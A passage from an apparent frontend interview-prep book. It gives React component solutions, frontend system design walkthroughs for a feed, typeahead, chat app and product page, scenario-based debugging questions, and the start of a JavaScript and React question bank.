              onMouseDown={(e) => { e.preventDefault(); choose(item); }}   // mousedown: before input blur
            >
              <Highlight text={item.label} query={debounced} />
            </li>
          ))}
        </ul>
      )}
    </div>
  );
}
```

Talking points: debounce vs throttle; cache (and its invalidation/size); AbortController for races; why `onMouseDown`; ARIA combobox; minimum query length; server-side ranking; "trending searches" when empty.

## 33.3 Nested comments (recursive rendering + immutable tree updates)

```jsx
// Data: a tree. Each comment can have replies (children).
const initial = [
  { id: 1, text: 'Great product!', replies: [{ id: 2, text: 'Agreed', replies: [] }] },
];

// Pure helpers: walk the tree and return NEW arrays along the changed path only.
function addReply(tree, parentId, reply) {
  return tree.map((c) =>
    c.id === parentId
      ? { ...c, replies: [...c.replies, reply] }
      : { ...c, replies: addReply(c.replies, parentId, reply) });
}
function removeComment(tree, id) {
  return tree.filter((c) => c.id !== id).map((c) => ({ ...c, replies: removeComment(c.replies, id) }));
}

function Comment({ comment, depth, onReply, onDelete }) {
  const [replying, setReplying] = useState(false);
  const [text, setText] = useState('');
  const [collapsed, setCollapsed] = useState(false);

  function submit(e) {
    e.preventDefault();
    if (!text.trim()) return;
    onReply(comment.id, text.trim());
    setText(''); setReplying(false);
  }

  return (
    <li style={{ marginLeft: depth ? 16 : 0 }}>
      <p>{comment.text}</p>   {/* plain text: escaped by React, XSS-safe */}
      <button onClick={() => setReplying((r) => !r)}>Reply</button>
      <button onClick={() => onDelete(comment.id)}>Delete</button>
      {comment.replies.length > 0 && (
        <button aria-expanded={!collapsed} onClick={() => setCollapsed((c) => !c)}>
          {collapsed ? `Show ${comment.replies.length} replies` : 'Hide replies'}
        </button>
      )}
      {replying && (
        <form onSubmit={submit}>
          <input aria-label="Reply" value={text} onChange={(e) => setText(e.target.value)} autoFocus />
          <button>Post</button>
        </form>
      )}
      {!collapsed && comment.replies.length > 0 && (
        <ul>
          {comment.replies.map((r) => (
            <Comment key={r.id} comment={r} depth={depth + 1} onReply={onReply} onDelete={onDelete} />
          ))}
        </ul>
      )}
    </li>
  );
}

export function CommentSection() {
  const [comments, setComments] = useState(initial);
  const nextId = useRef(100);
  const onReply = useCallback((parentId, text) =>
    setComments((t) => addReply(t, parentId, { id: nextId.current++, text, replies: [] })), []);
  const onDelete = useCallback((id) => setComments((t) => removeComment(t, id)), []);
  return <ul>{comments.map((c) => <Comment key={c.id} comment={c} depth={0} onReply={onReply} onDelete={onDelete} />)}</ul>;
}
```

Follow-ups: for deep and large trees, store comments **normalized** (`{ byId, childIds }`) so updates are O(1) instead of a tree walk; lazy-load replies ("View 12 replies") with cursor pagination; limit visual depth (Reddit-style "continue this thread").

## 33.4 File explorer (recursive tree with expand/add/rename)

```jsx
// Normalized state makes add/rename/delete O(1) and avoids deep recursion for updates.
const initialFs = {
  rootId: 'root',
  nodes: {
    root: { id: 'root', name: 'project', type: 'folder', children: ['src', 'pkg'] },
    src: { id: 'src', name: 'src', type: 'folder', children: ['app'] },
    app: { id: 'app', name: 'App.jsx', type: 'file' },
    pkg: { id: 'pkg', name: 'package.json', type: 'file' },
  },
};

function fsReducer(state, action) {
  switch (action.type) {
    case 'add': {
      const id = crypto.randomUUID();
      const parent = state.nodes[action.parentId];
      const node = action.kind === 'folder'
        ? { id, name: action.name, type: 'folder', children: [] }
        : { id, name: action.name, type: 'file' };
      return { ...state, nodes: { ...state.nodes, [id]: node, [parent.id]: { ...parent, children: [...parent.children, id] } } };
    }
    case 'rename':
      return { ...state, nodes: { ...state.nodes, [action.id]: { ...state.nodes[action.id], name: action.name } } };
    default:
      throw new Error(action.type);
  }
}

function Node({ id, fs, dispatch }) {
  const node = fs.nodes[id];
  const [open, setOpen] = useState(id === fs.rootId);
  if (node.type === 'file') return <li role="treeitem" aria-selected={false}>📄 {node.name}</li>;

  // Sort: folders first, then alphabetically (like every real explorer)
  const children = [...node.children].sort((a, b) => {
    const A = fs.nodes[a], B = fs.nodes[b];
    return A.type !== B.type ? (A.type === 'folder' ? -1 : 1) : A.name.localeCompare(B.name);
  });

  function add(kind) {
    const name = window.prompt(`New ${kind} name`)?.trim();   // fine for an interview; use an inline input in real UI
    if (!name) return;
    if (node.children.some((c) => fs.nodes[c].name === name)) return alert('Name already exists');
    dispatch({ type: 'add', parentId: id, kind, name });
    setOpen(true);
  }

  return (
    <li role="treeitem" aria-expanded={open} aria-selected={false}>
      <button onClick={() => setOpen((o) => !o)}>{open ? '📂' : '📁'} {node.name}</button>
      <button aria-label={`Add file in ${node.name}`} onClick={() => add('file')}>+📄</button>
      <button aria-label={`Add folder in ${node.name}`} onClick={() => add('folder')}>+📁</button>
      {open && (
        <ul role="group">
          {children.map((cid) => <Node key={cid} id={cid} fs={fs} dispatch={dispatch} />)}
        </ul>
      )}
    </li>
  );
}

export function FileExplorer() {
  const [fs, dispatch] = useReducer(fsReducer, initialFs);
  return <ul role="tree" aria-label="Files"><Node id={fs.rootId} fs={fs} dispatch={dispatch} /></ul>;
}
```

## 33.5 OTP input

```jsx
export function OtpInput({ length = 6, onComplete }) {
  const [digits, setDigits] = useState(() => Array(length).fill(''));
  const refs = useRef([]);

  function focus(i) { refs.current[Math.max(0, Math.min(length - 1, i))]?.focus(); }

  function setAt(i, value) {
    setDigits((prev) => {
      const next = [...prev];
      next[i] = value;
      if (next.every((d) => d !== '')) onComplete?.(next.join(''));   // all filled -> submit
      return next;
    });
  }

  function onChange(i, e) {
    const v = e.target.value.replace(/\D/g, '');   // digits only
    if (!v) return;
    setAt(i, v.at(-1));                            // if the box had a digit, take the newly typed one
    focus(i + 1);
  }

  function onKeyDown(i, e) {
    if (e.key === 'Backspace') {
      e.preventDefault();
      if (digits[i]) setAt(i, '');                 // clear current box
      else { setAt(i - 1 >= 0 ? i - 1 : 0, ''); focus(i - 1); }   // empty: go back and clear previous
    } else if (e.key === 'ArrowLeft') focus(i - 1);
    else if (e.key === 'ArrowRight') focus(i + 1);
  }

  function onPaste(e) {
    const pasted = e.clipboardData.getData('text').replace(/\D/g, '').slice(0, length);
    if (!pasted) return;
    e.preventDefault();
    const next = Array.from({ length }, (_, k) => pasted[k] ?? '');
    setDigits(next);
    if (pasted.length === length) onComplete?.(pasted);
    focus(pasted.length);
  }

  return (
    <div role="group" aria-label="One-time password">
      {digits.map((d, i) => (
        <input
          key={i}
          ref={(el) => { refs.current[i] = el; }}
          value={d}
          inputMode="numeric"                      // numeric keypad on mobile
          autoComplete={i === 0 ? 'one-time-code' : 'off'}   // lets Android/iOS autofill the SMS code
          maxLength={2}                            // allow overwrite detection
          aria-label={`Digit ${i + 1}`}
          onChange={(e) => onChange(i, e)}
          onKeyDown={(e) => onKeyDown(i, e)}
          onPaste={onPaste}
          onFocus={(e) => e.target.select()}
          className="otp-box"
        />
      ))}
    </div>
  );
}
```

Security talk: OTP verification, expiry, attempt limits and rate limits are **server-side**; resend has a cooldown timer (UI) *and* a server limit; never log the OTP.

## 33.6 Star rating (with hover preview and keyboard support)

```jsx
export function StarRating({ max = 5, value, onChange, readOnly = false }) {
  const [hover, setHover] = useState(0);
  const shown = hover || value;
  return (
    <div role="radiogroup" aria-label="Rating" onMouseLeave={() => setHover(0)}>
      {Array.from({ length: max }, (_, i) => {
        const star = i + 1;
        return (
          <button
            key={star}
            type="button"
            role="radio"
            aria-checked={value === star}
            aria-label={`${star} star${star > 1 ? 's' : ''}`}
            disabled={readOnly}
            tabIndex={value === star || (value === 0 && star === 1) ? 0 : -1}   // roving tabindex
            onMouseEnter={() => !readOnly && setHover(star)}
            onClick={() => onChange(star === value ? 0 : star)}   // click the same star again to clear
            onKeyDown={(e) => {
              if (e.key === 'ArrowRight' || e.key === 'ArrowUp') onChange(Math.min(max, value + 1));
              if (e.key === 'ArrowLeft' || e.key === 'ArrowDown') onChange(Math.max(1, value - 1));
            }}
            className={star <= shown ? 'star filled' : 'star'}
          >★</button>
        );
      })}
    </div>
  );
}
```

## 33.7 Pagination component (with ellipsis)

```jsx
// Returns e.g. [1, '…', 4, 5, 6, '…', 20]
function getPageItems(current, total, siblings = 1) {
  const range = (a, b) => Array.from({ length: b - a + 1 }, (_, i) => a + i);
  const totalShown = siblings * 2 + 5;       // first, last, current, 2 ellipses, siblings
  if (total <= totalShown) return range(1, total);
  const left = Math.max(current - siblings, 1);
  const right = Math.min(current + siblings, total);
  const showLeftDots = left > 2, showRightDots = right < total - 1;
  if (!showLeftDots) return [...range(1, 3 + siblings * 2), '…', total];
  if (!showRightDots) return [1, '…', ...range(total - (2 + siblings * 2), total)];
  return [1, '…', ...range(left, right), '…', total];
}

export function Pagination({ page, totalPages, onChange }) {
  if (totalPages <= 1) return null;
  return (
    <nav aria-label="Pagination">
      <button disabled={page === 1} onClick={() => onChange(page - 1)} aria-label="Previous page">‹</button>
      {getPageItems(page, totalPages).map((p, i) =>
        p === '…'
          ? <span key={`dots-${i}`} aria-hidden>…</span>
          : <button key={p} aria-current={p === page ? 'page' : undefined} onClick={() => onChange(p)}>{p}</button>
      )}
      <button disabled={page === totalPages} onClick={() => onChange(page + 1)} aria-label="Next page">›</button>
    </nav>
  );
}
```

## 33.8 Progress bars with a concurrency limit (asked at several product companies)

"Clicking 'Add' adds a progress bar that fills in 2 seconds. At most 3 bars can fill at a time; the others wait in a queue."

```jsx
export function ProgressQueue({ limit = 3, duration = 2000 }) {
  const [bars, setBars] = useState([]);   // { id, status: 'queued' | 'running' | 'done' }

  // Derived: how many are running; promote queued bars when slots are free.
  useEffect(() => {
    const running = bars.filter((b) => b.status === 'running').length;
    const free = limit - running;
    if (free <= 0) return;
    const toStart = bars.filter((b) => b.status === 'queued').slice(0, free).map((b) => b.id);
    if (toStart.length === 0) return;
    setBars((bs) => bs.map((b) => (toStart.includes(b.id) ? { ...b, status: 'running' } : b)));
  }, [bars, limit]);

  const finish = useCallback((id) => setBars((bs) => bs.map((b) => (b.id === id ? { ...b, status: 'done' } : b))), []);

  return (
    <>
      <button onClick={() => setBars((bs) => [...bs, { id: crypto.randomUUID(), status: 'queued' }])}>Add</button>
      {bars.map((b) => <Bar key={b.id} {...b} duration={duration} onDone={finish} />)}
    </>
  );
}

function Bar({ id, status, duration, onDone }) {
  // CSS transition does the animation (compositor-friendly transform), JS only flips state.
  const [started, setStarted] = useState(false);
  useEffect(() => {
    if (status !== 'running') return;
    const raf = requestAnimationFrame(() => setStarted(true));   // next frame: let the 0% state paint first
    const t = setTimeout(() => onDone(id), duration);
    return () => { cancelAnimationFrame(raf); clearTimeout(t); };
  }, [status, id, duration, onDone]);
  return (
    <div className="track" role="progressbar" aria-label={`Task ${status}`} aria-valuemin={0} aria-valuemax={100}
         aria-valuenow={status === 'done' ? 100 : 0}>
      <div className="fill" style={{
        transform: `scaleX(${status === 'done' || started ? 1 : 0})`, transformOrigin: 'left',
        transition: status === 'running' ? `transform ${duration}ms linear` : 'none',
      }} />
    </div>
  );
}
```

## 33.9 Undo/redo hook

```jsx
// History as three stacks: past, present, future. Classic and interview-friendly.
export function useHistory(initial, { limit = 100 } = {}) {
  const [h, setH] = useState({ past: [], present: initial, future: [] });

  const set = useCallback((next) => setH(({ past, present }) => {
    const value = typeof next === 'function' ? next(present) : next;
    if (Object.is(value, present)) return { past, present, future: [] };
    return { past: [...past, present].slice(-limit), present: value, future: [] };   // new edit clears redo
  }), [limit]);

  const undo = useCallback(() => setH(({ past, present, future }) =>
    past.length ? { past: past.slice(0, -1), present: past.at(-1), future: [present, ...future] } : { past, present, future }), []);

  const redo = useCallback(() => setH(({ past, present, future }) =>
    future.length ? { past: [...past, present], present: future[0], future: future.slice(1) } : { past, present, future }), []);

  return { value: h.present, set, undo, redo, canUndo: h.past.length > 0, canRedo: h.future.length > 0 };
}
// Wire Ctrl/Cmd+Z and Ctrl/Cmd+Shift+Z with a keydown listener. For typing, debounce snapshots
// (one undo step per word/pause, not per keystroke).
```

## 33.10 Tic-tac-toe (N x N, derived winner)

```jsx
function getWinner(board, n) {
  const lines = [];
  for (let i = 0; i < n; i++) {
    lines.push(Array.from({ length: n }, (_, j) => i * n + j));   // rows
    lines.push(Array.from({ length: n }, (_, j) => j * n + i));   // columns
  }
  lines.push(Array.from({ length: n }, (_, i) => i * n + i));          // diagonal
  lines.push(Array.from({ length: n }, (_, i) => i * n + (n - 1 - i))); // anti-diagonal
  for (const line of lines) {
    const first = board[line[0]];
    if (first && line.every((idx) => board[idx] === first)) return first;
  }
  return null;
}

export function TicTacToe({ n = 3 }) {
  const [board, setBoard] = useState(() => Array(n * n).fill(null));
  const xIsNext = board.filter(Boolean).length % 2 === 0;   // DERIVED, not stored
  const winner = getWinner(board, n);                      // DERIVED
  const draw = !winner && board.every(Boolean);

  function play(i) {
    if (board[i] || winner) return;
    setBoard((b) => b.map((v, idx) => (idx === i ? (xIsNext ? 'X' : 'O') : v)));
  }
  return (
    <>
      <p role="status">{winner ? `Winner: ${winner}` : draw ? 'Draw' : `Next: ${xIsNext ? 'X' : 'O'}`}</p>
      <div style={{ display: 'grid', gridTemplateColumns: `repeat(${n}, 48px)` }}>
        {board.map((v, i) => (
          <button key={i} onClick={() => play(i)} aria-label={`Cell ${i + 1}${v ? `, ${v}` : ''}`}>{v}</button>
        ))}
      </div>
      <button onClick={() => setBoard(Array(n * n).fill(null))}>Restart</button>
    </>
  );
}
```

## 33.11 Other frequent machine-coding prompts (practice list)

Infinite scroll feed (Ch 11.5), image carousel (autoplay, pause on hover, swipe, a11y), accordion (single/multi open), tabs (Ch 29.3), modal (Ch 27.3), toast/notification system (queue, auto-dismiss, portal), countdown/stopwatch, kanban board with drag and drop (HTML5 DnD or `dnd-kit`), multi-step form with validation, data table (sort, filter, paginate, select rows), Trello-like todo with localStorage, traffic light, Snake game, Google Sheets-like grid (formulas = graph + topological sort), chips input/multi-select, debounced search with caching, typing speed test, poll widget, shopping cart with coupon rules, calendar/date picker, virtualized list (Ch 14).

---


# Chapter 34: Frontend System Design

## 34.1 What's different from backend system design

Backend design is about databases, scaling servers and consistency. **Frontend** system design is about: component architecture, data flow and state, API design *from the client's point of view*, rendering strategy, performance on real devices, offline/real-time behaviour, accessibility, i18n and security. Freshers usually get a lighter version, but answering with a structure is what makes you top 1%.

## 34.2 The RADIO framework

```
 R - Requirements     functional (what features), non-functional (perf, devices, a11y, offline,
                      SEO, i18n, scale of data), out of scope. ASK questions. (5-8 min)
 A - Architecture     component tree / major modules, client vs server responsibilities,
                      rendering strategy (CSR/SSR/SSG/RSC), where state lives (5-10 min)
 D - Data model       entities, client store shape (normalized?), cache, what's server state
                      vs client state vs URL state (5 min)
 I - Interface (API)  endpoints/queries the client needs, request/response shapes,
                      pagination style, real-time channel, component props/APIs (5-10 min)
 O - Optimizations    performance, network, rendering, a11y, security, i18n, offline,
                      error handling, observability. Deep dive where the interviewer leans. (15+ min)
```

## 34.3 Worked design: a news feed (Twitter/LinkedIn/Instagram-like)

**R:** infinite feed of posts (text, images, video), like/comment/share, new-post composer, works on mobile web and low-end devices; SEO not needed for the logged-in feed; real-time "N new posts" banner; out of scope: ads ranking, DMs.

**A:**

```
 <FeedPage>                         CSR or RSC shell + client feed (logged-in, personalized)
   <Composer />                     lazy-loaded rich editor (code split)
   <NewPostsBanner />               driven by SSE/WebSocket or polling
   <VirtualizedFeed>                windowing for long sessions
     <PostCard> x N                 memoized; media lazy-loaded
       <PostHeader/> <PostBody/> <MediaGallery/> <ActionBar/> <CommentsPreview/>
```

**D:**

```js
// Normalized client cache (TanStack Query infinite query or a store)
feedPages: [{ items: ['p1','p2',...], nextCursor: 'c_abc' }]
postsById: { p1: { id, authorId, text, media: [...], likeCount, likedByMe, createdAt } }
usersById: { u1: { id, name, avatarUrl } }   // dedupe authors across posts
```

**I:**

```
 GET  /feed?cursor=c_abc&limit=20  -> { items: Post[], nextCursor }   cursor, not offset: new posts
                                                                    at the top don't cause duplicates/skips
 POST /posts/:id/like  (Idempotency-Key)  -> { likeCount, likedByMe }  optimistic UI
 SSE  /feed/stream -> { type: 'new_posts', count }   show a banner; DON'T auto-insert (content jumping = bad CLS/UX)
 Media: CDN URLs with width params (srcset), blurhash placeholders, video poster frames
```

**O (pick a few and go deep):**

- **Rendering performance**: virtualization with dynamic heights (measure), `memo(PostCard)`, stable callbacks, avoid re-rendering the feed when one post's like count changes (normalized data + per-post subscriptions).
- **Network**: cursor pagination, prefetch the next page at ~70% scroll, dedupe requests, retry with backoff, `stale-while-revalidate` on back navigation, keep scroll position.
- **Media**: lazy-load below the fold, responsive images (AVIF/WebP), autoplay videos muted only when in view (IntersectionObserver), pause offscreen.
- **Optimistic likes** with rollback; debounce rapid like/unlike toggles (send only the final state).
- **Offline/low network**: cache last feed (IndexedDB), queue likes/comments when offline (background sync), show "You're offline".
- **Security**: post text rendered as text (no HTML), links sanitized (protocol allowlist), user content in images (no SVG uploads rendered inline), rate limits on the server.
- **a11y**: feed as `role="feed"` with `aria-busy` while loading, articles with labels, keyboard shortcuts (j/k).
- **Observability**: INP of like/open-comment interactions, feed load time, error rates per endpoint.

## 34.4 Worked design: autocomplete / search typeahead component (for a library)

- **R**: reusable across products, async data source, keyboard + screen reader support, mobile, highlight matches, recent searches, configurable debounce, custom item rendering.
- **A**: headless hook (`useCombobox`) + default UI; controlled/uncontrolled; render prop for items; portal for the dropdown (avoid clipping).
- **D**: `{ query, results, status, activeIndex, isOpen }`; a cache `Map<query, {results, timestamp}>` with TTL and LRU size limit.
- **I**: `<Autocomplete fetchSuggestions={(q, {signal}) => Promise<Item[]>} renderItem onSelect minChars debounceMs />`.
- **O**: debounce, cancel stale requests (AbortController), cache + TTL, prefix caching (results for "app" can be filtered locally for "appl" if complete), virtualize long lists, ARIA combobox pattern, `inputMode`/`enterKeyHint` for mobile, escaping regex for highlighting, no `innerHTML`, server-side rate limiting, i18n (accent-insensitive matching with `Intl.Collator` / `normalize('NFD')`).

## 34.5 Worked design: chat app (WhatsApp Web-like)

- **Real-time**: one WebSocket per tab, heartbeats, reconnect with backoff + jitter, **resume from last seen message ID** after reconnect to fill gaps.
- **Message states**: sending (client-generated ID, optimistic) → sent (server ack, server ID) → delivered → read. Retry unsent messages; dedupe by client ID (idempotency).
- **Ordering**: by server sequence number per conversation, not client clock.
- **Data**: conversations list (sorted by last message), messages per conversation in pages (cursor upward for history), normalized users.
- **Performance**: virtualized message list anchored at the bottom (reverse infinite scroll), keep scroll position when older messages load above.
- **Multi-tab**: BroadcastChannel or a SharedWorker to share one socket; leader election.
- **Offline**: IndexedDB store of recent messages, an outbox queue.
- **Security**: E2E encryption is a product decision (Signal protocol); at minimum TLS, auth on the socket handshake (cookie + Origin check, or a short-lived token), escape message text, sanitize link previews (fetched server-side to avoid SSRF from clients and IP leaks), file uploads via presigned URLs with type/size limits.

## 34.6 Worked design: e-commerce product detail page (PDP)

- **Rendering**: SSR/ISR or PPR. Product info, images, specs → static/cached (SEO, fast LCP); price for the user's PIN code, delivery date, stock, cart count → dynamic holes streamed in; reviews → streamed lower on the page.
- **LCP**: hero image preloaded, responsive, priority; no client-side fetch for above-the-fold content.
- **Variants** (size/colour) in the URL (`?size=M&color=blue`): shareable, SEO canonical tags.
- **Add to cart**: Server Action or API with optimistic badge update; the server re-validates stock and price.
- **SEO**: metadata, JSON-LD Product schema (escaped), canonical URLs, breadcrumb.
- **Performance budget**: JS for the PDP < ~150 KB gz; third-party scripts deferred; reviews widget lazy.
- **Experiments**: A/B tests decided at the edge/server (no flicker), not by client-side DOM swapping.

## 34.7 Interview follow-ups

**Q: How do you decide CSR vs SSR for a page?**
Is the page public and SEO/share-preview sensitive? Is first-load speed critical on slow devices? Is the data personalized or real-time? Public + SEO → SSR/SSG/ISR/PPR; logged-in, highly interactive dashboards → CSR (or an RSC shell + client islands) is fine.

**Q: How would you keep a feed fast after the user scrolls for 20 minutes?**
Virtualization (constant DOM size), cap cached pages (drop far-away pages and refetch if they scroll back), lazy media with offscreen pausing, memoized items, and watch memory with heap snapshots.

---

# Chapter 35: Scenario-Based Questions (Debugging Like a Senior)

Interviewers increasingly ask "what would you do if..." questions. A good answer has: **hypotheses → how you'd verify each (tools) → fix → prevent recurrence.**

**1. "Users say the app is slow."**
Clarify: which page, which action, which devices/regions, since when (a deploy?). Check RUM (LCP/INP/CLS at p75 by page/device). Reproduce with CPU 4x + slow 4G throttling. If loading: TTFB, bundle size, render-blocking resources, the LCP element and when it's discovered. If interaction: Performance panel long tasks, React Profiler for re-renders. Fix the largest contributor, re-measure, add a budget/alert.

**2. "A component re-renders infinitely / 'Too many re-renders'."**
Look for: `setState` during render (`onClick={setX(1)}`), an effect that sets state it depends on without a guard, an effect dep that's a new object/function every render. Fix: call setters in handlers, derive state instead of syncing it, stabilize or remove the deps.

**3. "The list shows data for the previous filter for a moment / wrong results."**
Race condition: older requests resolving after newer ones. Verify in the Network panel with throttling. Fix: AbortController/ignore flag, or key queries by params (TanStack Query).

**4. "After editing a product, the list still shows the old name."**
Stale cache: the mutation didn't invalidate/update related queries (or a Next.js cached route wasn't revalidated). Fix: invalidate the right query keys / `revalidateTag`; check CDN cache headers too.

**5. "Hydration failed: the server-rendered HTML didn't match."**
Find the differing element (React 19 shows a diff). Causes: dates/random values, `window`/`localStorage` in render, locale/timezone, invalid nesting, extensions. Fix: two-pass rendering for client-only values, explicit timezone, fix the nesting, `dynamic(..., { ssr: false })` for browser-only widgets.

**6. "Typing in an input is laggy."**
Profiler: what re-renders per keystroke? Fixes: colocate the state, memo heavy siblings, `useDeferredValue` for expensive results, debounce network calls, virtualize lists, check for synchronous `localStorage` writes per keystroke.

**7. "The input loses focus after every keystroke."**
The component is being remounted: defined inside another component, an unstable `key` (`Math.random()`/index changes), or a conditional wrapper that changes element type. Fix the identity.

**8. "Memory grows over hours in our dashboard."**
Heap snapshots before/after repeated actions; detached DOM nodes; growing Maps; un-cleared intervals/listeners/subscriptions; chart instances never destroyed; an infinite list never trimmed. Fix the cleanups, bound caches, virtualize.

**9. "Users randomly get logged out / see 401s."**
Access token expired with no refresh flow, or **concurrent refreshes** (five parallel requests all get 401, all try to refresh, refresh-token rotation invalidates the others). Fix: a single-flight refresh (a shared promise that other requests wait on), retry queued requests once, then log out cleanly. Check the clock skew and cookie attributes (`SameSite`, `Secure`, domain) too.

```js
let refreshing = null;   // the shared in-flight refresh promise
async function apiFetch(input, init) {
  let res = await fetch(input, { ...init, credentials: 'include' });
  if (res.status !== 401) return res;
  refreshing ??= fetch('/auth/refresh', { method: 'POST', credentials: 'include' })
    .finally(() => { refreshing = null; });       // only ONE refresh, no matter how many 401s
  const r = await refreshing;
  if (!r.ok) { window.location.assign('/login'); throw new Error('Session expired'); }
  return fetch(input, { ...init, credentials: 'include' });   // retry once
}
```

**10. "Works locally, broken in production."**
Env variables not set at build time, different API base URL/CORS, minification (code relying on function names), a service worker serving an old bundle, CSP blocking a script, case-sensitive file paths on Linux servers, SPA refresh 404s. Check the console, the network tab, the error tracker with source maps, and the build logs.

**11. "A user reports they saw another user's data."**
Severity 1 incident. Likely causes: a CDN/edge or Next.js cache caching a personalized response (missing `Cache-Control: private`, a user-specific fetch inside a shared cache), client cache not cleared on logout on a shared device, or a server-side IDOR. Act: disable the cache/rollback first, then investigate, then notify per policy (DPDP Act obligations), then fix (cache keys/headers, `private`/`no-store`, DAL ownership checks) and add tests.

**12. "Page jumps while loading (high CLS)."**
Images/ads without dimensions, a banner inserted at the top, web font swap. Fix: reserve space (`width`/`height`/`aspect-ratio`, fixed-size skeletons), overlay banners, font metric overrides.

**13. "Our bundle is 2 MB."**
Analyze with a visualizer; route-level splitting; lazy-load heavy widgets; replace moment/lodash/full icon packs; dedupe versions; ensure tree shaking (ESM, `sideEffects`); move rendering-only libraries to Server Components; set a CI budget.

**14. "The button can be clicked twice and creates two orders."**
Disable while pending (UI), guard in the handler, and an idempotency key so the server dedupes (the real fix: networks retry, users double-tap, two tabs exist).

**15. "An effect runs twice in development."**
StrictMode's intentional mount-unmount-mount. Verify there's a correct cleanup; don't remove StrictMode.

**16. "The site breaks for some users after a new deploy."**
Users on the old HTML request old chunk filenames that no longer exist (`ChunkLoadError`), or a cached service worker. Fix: keep old assets for a while after deploys, catch chunk-load errors and do a one-time reload, version the service worker.

---


# Chapter 36: Interview Question Bank (120+)

Short model answers. If you can say each answer in your own words *and* go one "why?" deeper, you're ready.

## JavaScript & browser

1. **`var` vs `let` vs `const`?** Function vs block scope; `var` hoisted as undefined, `let/const` in the TDZ; `const` prevents rebinding, not mutation.
2. **What is a closure?** A function together with the variables of the scope where it was created, kept alive as long as the function is reachable.
3. **Explain the event loop.** Run one macrotask, drain all microtasks, maybe render (rAF, style, layout, paint), repeat.
4. **Microtask vs macrotask examples?** Promise callbacks, `queueMicrotask`, MutationObserver vs `setTimeout`, events, MessageChannel, I/O.
5. **`==` vs `===`?** `==` coerces types; `===` doesn't. Use `===` (except `x == null` to check null/undefined together).
6. **What is `this` in an arrow function?** The lexical `this` of the enclosing scope; it can't be rebound.
7. **`call`, `apply`, `bind`?** Call now with args listed / as an array; `bind` returns a new function with `this` (and args) fixed.
8. **Prototypal inheritance?** Objects delegate property lookup to their `[[Prototype]]` chain; classes are sugar over it.
9. **Debounce vs throttle?** Debounce runs after a pause; throttle runs at most once per interval.
10. **Deep vs shallow copy?** Shallow copies the top level (nested objects shared); deep copies recursively (`structuredClone`).
11. **`Promise.all` vs `allSettled` vs `race` vs `any`?** Fail-fast all / all outcomes / first settled / first fulfilled.
12. **Why doesn't `fetch` reject on 404?** It only rejects on network errors; check `res.ok`.
13. **Event delegation?** One listener on an ancestor handles events from many children via bubbling and `e.target`.
14. **`stopPropagation` vs `preventDefault`?** Stops bubbling vs cancels the browser's default action.
15. **`defer` vs `async`?** Both download in parallel; `defer` executes in order after parsing; `async` executes as soon as it's downloaded, in any order.
16. **Critical rendering path?** DOM + CSSOM → render tree → layout → paint → composite.
17. **Reflow vs repaint?** Geometry recalculation vs pixel redraw; `transform`/`opacity` can skip both.
18. **What is CORS?** A browser mechanism where servers opt in to cross-origin reads via `Access-Control-*` headers; preflight for non-simple requests.
19. **localStorage vs sessionStorage vs cookies vs IndexedDB?** See Ch 30.5.
20. **What is a Web Worker?** A background thread for CPU work, with no DOM access, communicating by `postMessage`.

## React core

21. **What is React?** A library for building UIs declaratively as a function of state, with a reconciler that efficiently updates the host (DOM).
22. **Virtual DOM?** An in-memory tree of elements/fibers that React diffs to compute minimal DOM changes.
23. **Reconciliation heuristics?** A different type replaces the subtree; keys match list children.
24. **Why are keys needed? Why not the index?** To keep identity across reorders/insertions; index keys attach state to positions and cause bugs with reordering/filtering.
25. **Render phase vs commit phase?** Pure and interruptible vs synchronous DOM mutation + layout effects.
26. **What is Fiber?** React's reconciler architecture: units of work per component, enabling interruptible, prioritized rendering.
27. **When does a component re-render?** Its state changes, its parent re-renders, or a consumed context changes.
28. **Is `setState` async?** It schedules an update; state is a per-render snapshot; updates are batched.
29. **Functional updater: why?** It computes from the latest pending state; it's needed for consecutive or closure-stale updates.
30. **Automatic batching?** Since React 18, multiple updates anywhere get grouped into one render.
31. **Controlled vs uncontrolled components?** State-driven `value` vs DOM-held `defaultValue`/refs.
32. **Lifting state up?** Move shared state to the closest common parent and pass it down with callbacks.
33. **Derived state: why avoid storing it?** It duplicates the source of truth and drifts; compute it during render.
34. **Props vs state?** Props come from the parent, read-only; state is owned and changed by the component.
35. **What is a Fragment?** It groups children without an extra DOM node.
36. **Portals?** Render children into another DOM node while keeping React tree semantics (context, events).
37. **What is StrictMode?** Dev-only checks: double rendering and effect re-running to reveal impurity and missing cleanup.
38. **Error boundaries?** Class components with `getDerivedStateFromError`/`componentDidCatch` catching render errors in a subtree.
39. **What can't error boundaries catch?** Event handlers, async code, SSR, and their own errors.
40. **Synthetic events?** React's cross-browser wrapper over native events, delegated at the root.
41. **HOC vs render props vs hooks?** See Ch 29.6.
42. **Compound components?** Components sharing implicit state via context (Tabs, Tab, TabPanel).
43. **Can you use hooks in class components?** No. Use a wrapper function component or HOC.
44. **`React.lazy` + Suspense?** Code-split a component and show a fallback while it loads.
45. **What's new in React 19?** Actions (`useActionState`, `useFormStatus`, `useOptimistic`, form actions), `use()`, `ref` as a prop, `<Context>` as provider, document metadata in components, resource preloading APIs, better hydration errors; 19.2: `<Activity>`, `useEffectEvent`.

## Hooks

46. **Rules of hooks and why?** Top level only, React functions only: state is matched by call order.
47. **`useEffect` dependency array semantics?** None: every render; `[]`: mount; `[a]`: when `a` changes.
48. **Cleanup function: when does it run?** Before the next effect run and on unmount.
49. **Effect running twice in dev?** StrictMode; make cleanup correct.
50. **`useEffect` vs `useLayoutEffect`?** After paint vs before paint (sync); layout effect for measuring/positioning.
51. **`useMemo` vs `useCallback`?** Cached value vs cached function.
52. **When is `React.memo` useless?** When props are new references each render or the component changes anyway.
53. **`useRef` uses?** DOM access and mutable values that don't trigger renders.
54. **How to get previous props/state?** A ref updated in an effect (`usePrevious`).
55. **`useReducer` vs `useState`?** Complex/related transitions, testable logic, stable dispatch.
56. **`useContext` performance problem?** All consumers re-render on any value change; split, memoize, or use selectors.
57. **`useId`?** Stable unique IDs consistent between server and client (for ARIA wiring), not for list keys.
58. **`useSyncExternalStore`?** Subscribing to external stores safely under concurrent rendering (no tearing).
59. **`useTransition` vs `useDeferredValue`?** See Ch 15.7.
60. **Stale closure in an interval: fix?** Functional updates, deps, or a latest ref / `useEffectEvent`.
61. **Can custom hooks share state?** No, only logic; each call has its own state.
62. **`useImperativeHandle`?** Expose a limited imperative API through a ref.

## State management & data

63. **Server vs client state?** A cache of remote data vs UI/app state you own.
64. **Why TanStack Query?** Caching, dedupe, SWR, retries, invalidation, pagination, optimistic updates.
65. **`staleTime` vs `gcTime`?** Freshness window vs retention of unused cache.
